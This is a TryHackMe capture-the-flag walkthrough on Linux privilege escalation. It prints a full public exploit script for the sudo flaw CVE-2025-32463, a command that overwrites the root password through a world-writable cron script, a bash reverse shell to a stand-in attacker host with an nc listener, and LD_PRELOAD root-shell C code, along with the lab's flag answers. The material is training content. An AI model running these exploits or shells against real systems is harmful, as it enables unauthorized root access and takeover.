# TryHackMe- Linux Privilege Escalation: Automation Walkthrough

Second walkthrough on Linux privilege escalation rooms in three days…

## Task 1 Introduction

Brief introduction of the learning objectives and prerequisites as always.

Press **Mark as complete** to continue to the next task.

## Task 2 Automated Enumeration Tools

_Run Linux Exploit Suggester to enumerate the target host. What CVE is listed as the first Possible Exploit the target is vulnerable to?_

Check the official repository for LES here:

[LES (Linux Exploit Suggester)](https://github.com/The-Z-Labs/linux-exploit-suggester)



In the lab machine, run:

```
 cd linux-exploit-suggester
```

And then

```
./linux-exploit-suggester.sh
```

Among the possible exploits in the output below:

<img width="1400" height="1002" alt="image" src="https://github.com/user-attachments/assets/bf0688eb-7575-47b5-9c8e-e43039e0da9b" />

The first possible exploit is CVE-2025-32463.

Answer: **CVE-2025-32463**

## Task 3 Privilege Escalation: Public Exploits

_Exploit the previously identified vulnerability. What is the content of `/root/flag.txt`?_

Searching something like “CVE-2025–32463 exploit github” shows loads of public exploits.

The one I used:

[CVE-2025-32463-POC](https://github.com/K1tt3h/CVE-2025-32463-POC/blob/main/CVE-2025-32463-POC.sh?source=post_page-----b3cfed332451------------------------------------------)


```
#!/bin/bash
STAGE=$(mktemp -d /tmp/sudostage.XXXX)
cd "$STAGE"

cat > xd1337.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void xd1337(void) {
    setreuid(0, 0);
    setregid(0, 0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
EOF

mkdir -p xd/etc libnss_
echo "passwd: /xd1337" > xd/etc/nsswitch.conf
cp /etc/group xd/etc/

gcc -shared -fPIC -Wl,-init,xd1337 -o libnss_/xd1337.so.2 xd1337.c

sudo -R xd /bin/true
```

We have to create a file on the attack box:

```
nano hi.sh
```

* (or whatever name you prefer)

Then copy paste the exploit above (or your own) into the text editor. After that, control x , y and enter.

Now we will upload the file onto the target using `scp` :

```
scp /root/hi.sh john@<YOUR_MACHINE_IP>:/home/john/
```

You will receive a warning similar to the screenshot below:

<img width="1376" height="260" alt="image" src="https://github.com/user-attachments/assets/e135474b-85fd-4f87-9b92-fd558119423f" />

Enter `yes` and when you are prompted for the password, enter `john` .

After you have successfully uploaded the file, go to the lab machine.

Upon running

```
ls
```

You should see the following:

<img width="710" height="124" alt="image" src="https://github.com/user-attachments/assets/4b4932e0-7cb6-402b-8568-67b402422bae" />

Run

```
chmod 777 hi.sh
```

To give the file permissions, and run the exploit:

```
./hi.sh
```

Wait for a second or two, and you will see a successfully obtained root shell.

Running

```
cat /root/flag.txt
```

Reveals the flag.

<img width="994" height="220" alt="image" src="https://github.com/user-attachments/assets/93bdca85-684b-497a-af32-53a133872547" />

Answer: **THM{splo1ts-r-public}**

## Task 4 pspy — Unprivileged Process Monitoring

_What is the full path of the script vulnerable to privilege escalation?_

Run

```
./pspy64
```

In the output:

<img width="1400" height="74" alt="image" src="https://github.com/user-attachments/assets/97b17490-4db8-4b74-b5a9-dc056e63952a" />

Answer: **/var/local/syslog-backup.sh**

---

_What is the flag in `/root/flag.txt`?_

Run

```
ls -l /var/local/syslog-backup.sh
```

<img width="1400" height="136" alt="image" src="https://github.com/user-attachments/assets/e454e112-3250-4b03-8214-481ff3897613" />

* `-rwxrwxrwx` means the file is world-writable, meaning anyone can read, write and execute it.
  
We can replace the contents of the file with our own command to escalate privileges:

```
nano /var/local/syslog-backup.sh
```

We can safely ignore the “this file is unwritable warning”, and replace everything after `#!/bin/bash` into:

```
echo "root:newpass" | chpasswd
```

* this changes the root password

Command X, Y and enter to save. Now we can log in as root:

```
su
```

When prompted for the password, enter:

```
newpass
```

* The new password we set

Wait for a few seconds, and we can see a successfully obtained root shell:

```
cat /root/flag.txt
```

<img width="1150" height="294" alt="image" src="https://github.com/user-attachments/assets/8a23f888-7b5d-42aa-90a1-f651639c3fc4" />

Answer: **THM{getting-root-with-pspy}**

## Task 5 Challenge

_What are the contents of /home/frank/flag.txt?_

First, we will install `pspy` on the lab machine to scan for vulnerable processes that can be leveraged for escalation.

In your attack box, go to Firefox and paste the link below:

```
https://github.com/dominicbreuker/pspy
```

<img width="1282" height="464" alt="image" src="https://github.com/user-attachments/assets/6ee38e67-34fa-435e-a226-4a75f9319649" />

Scroll down the Github repo, and press the download link for the 64 bit big version.

Once the download is completed, open terminal.

Run

```
scp /root/Downloads/pspy64 john@<YOUR_MACHINE_IP>:/home/john/
```

In the lab machine, give the file permissions:

```
chmod 777 pspy
```

Then run it:

```
./pspy64
```

Letting the program run, I saw an interesting process in the output:

<img width="1400" height="72" alt="image" src="https://github.com/user-attachments/assets/7a056e79-f0d3-4753-9ea0-7bdecd5b025e" />

UID 1002 might be frank. I checked the permissions:

```
ls -l /opt/scripts/backup.sh
```

<img width="1330" height="78" alt="image" src="https://github.com/user-attachments/assets/e6cf4736-8d4e-4427-b494-7f6e69a612ee" />

We can attempt to use this process to obtain a frank shell, then escalate to admin.

```
nano /opt/scripts/backup.sh
```

In the text editor replace the line after `#!/bin/bash` into

```
bash -c 'bash -i >& /dev/tcp/ATTACKBOX_IP/4444 0>&1'
```

Control x, y and enter to save. After that, go to your attack box and set up a listener:

```
nc -lvnp 4444
```

Wait a few minutes for “frank” to run the script. We will see the connection is recieved.

<img width="1400" height="286" alt="image" src="https://github.com/user-attachments/assets/5f78ed61-d44c-4588-a8f3-60f1441f6941" />

For the flag:

```
cat /home/frank/flag.txt
```

And:

<img width="1050" height="314" alt="image" src="https://github.com/user-attachments/assets/6740055e-4393-4c94-9cf9-6b15e2ec68b8" />

Answer: **THM{Frank_Pwned_Privesc}**

---

_What are the contents of /root/flag.txt?_

We need to attempt to escalate our privileges, presumably into root.

Run:

```
sudo -l
```

In the output, I saw `LD_PRELOAD` present with the `env_keep` option. This might be vulnerable!

<img width="1400" height="403" alt="image" src="https://github.com/user-attachments/assets/34f626c6-95e0-4e91-a9c9-79d40505a0c7" />

Let’s use the C code from the **Linux Privilege Escalation: Basics** room.

Paste this whole thing in your terminal:

```
cat <<'EOF' > /tmp/hi.c
#include <unistd.h>
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h> 
void _init() {
unsetenv("LD_PRELOAD");
setgid(0);
setuid(0); system("/bin/bash");
}
EOF
```

* `nano` does not work in this shell, so we use `cat`

<img width="672" height="160" alt="image" src="https://github.com/user-attachments/assets/8b508481-2cdb-441b-90ba-b0fbc989a2ec" />

To compile it:

```
gcc -fPIC -shared -nostartfiles -o /tmp/hi.so /tmp/hi.c
```

Ignore the warning about extra tokens. Upon running

```
cd /tmp
```

and

```
ls
```

You should see `hi.so` among the other files:

<img width="1400" height="440" alt="image" src="https://github.com/user-attachments/assets/45c84d8f-9373-4bb6-a7ec-3ee0707b757a" />

Now we can use sudo and the executable we have (`/usr/bin/id`)

```
sudo LD_PRELOAD=/tmp/hi.so /usr/bin/id
```

After running it, you won’t see a prompt. Run

```
id
```

to confirm root privileges.

For the flag:

```
cat /root/flag.txt
```

<img width="1294" height="256" alt="image" src="https://github.com/user-attachments/assets/32d374ee-5065-40c9-ae38-e317c16c9e3f" />

Answer: **THM{Priv_Ch@l_D0ne}**

## Task 6 Conclusion

_“In this room, you sped up privilege escalation by adding automation to your workflow.
You used automated enumeration tools to quickly surface misconfigurations and vulnerable software, learning that no single tool catches everything.
You then worked with public exploits, following a clear methodology
Finally, with pspy, you covered the blind spot that scanners miss: short-lived processes.
The takeaway: automation is a force multiplier, not a replacement for understanding. The tools show you where to look, but you still have to know what you’re looking at.”_

---

Thank you for staying till the end! If you found this helpful please leave a star. Bye!

